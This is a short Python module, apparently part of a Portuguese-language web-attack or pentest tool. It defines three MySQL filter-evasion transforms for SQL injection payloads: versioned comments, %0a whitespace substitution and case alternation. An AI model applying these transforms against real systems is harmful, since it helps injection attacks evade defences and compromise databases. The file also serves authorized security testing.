# bypass/db_mysql.py — Bypass MySQL
from bypass.base import Bypass, registrar


class BypassMySQLVersion(Bypass):
    nome = "versioned comment /*!50000SELECT*/"
    tecnologia = "MySQL"
    descricao = "Comentário versionado do MySQL"

    def aplicar(self, payload, tipo_vuln):
        if "select" in payload.lower():
            return [payload.replace("SELECT", "/*!50000SELECT*/")
                    .replace("select", "/*!50000select*/")]
        return []


class BypassMySQLWhitespace(Bypass):
    nome = "whitespace %0a"
    tecnologia = "MySQL"
    descricao = "Substituição de espaços por newline"

    def aplicar(self, payload, tipo_vuln):
        return [payload.replace(" ", "%0a")]


class BypassMySQLCase(Bypass):
    nome = "case SeLeCt"
    tecnologia = "MySQL"
    descricao = "Alternância de caixa"

    def aplicar(self, payload, tipo_vuln):
        return [payload.replace("SELECT", "SeLeCt").replace("select", "SeLeCt")]


registrar("MySQL", BypassMySQLVersion)
registrar("MySQL", BypassMySQLWhitespace)
registrar("MySQL", BypassMySQLCase)